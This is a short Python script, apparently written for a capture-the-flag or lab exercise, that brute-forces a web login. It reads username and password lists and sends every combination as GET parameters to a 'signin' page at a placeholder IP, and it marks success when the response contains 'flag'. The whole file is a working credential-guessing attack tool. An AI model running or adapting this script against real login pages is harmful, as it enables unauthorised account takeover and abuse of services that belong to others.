#!/usr/bin/env python3
import urllib.request
import urllib.parse

BASE_URL = "http://x.x.x.x/"


def read_list(path):
	with open(path) as f:
		return list(dict.fromkeys(l.strip() for l in f if l.strip()))


def try_login(username, password):
	url = BASE_URL + "?" + urllib.parse.urlencode({
	    "page": "signin",
	    "username": username,
	    "password": password,
	    "Login": "Login"
	})
	req = urllib.request.Request(url, headers={"User-Agent": "local-test-script"})
	with urllib.request.urlopen(req) as res:
		body = res.read().decode()
	return body.__contains__("flag"), f"HTTP {res.status} ({len(body)} bytes) — {username}/{password}"


users = read_list("usernames.txt")
passwords = read_list("passwords.txt")

for n, (u, p) in enumerate(((u, p) for u in users for p in passwords), 1):
	ok, info = try_login(u, p)
	print(f"[{n}] {'OK' if ok else 'FAIL'} - {info}")

print(f"Done. Total: {n}")
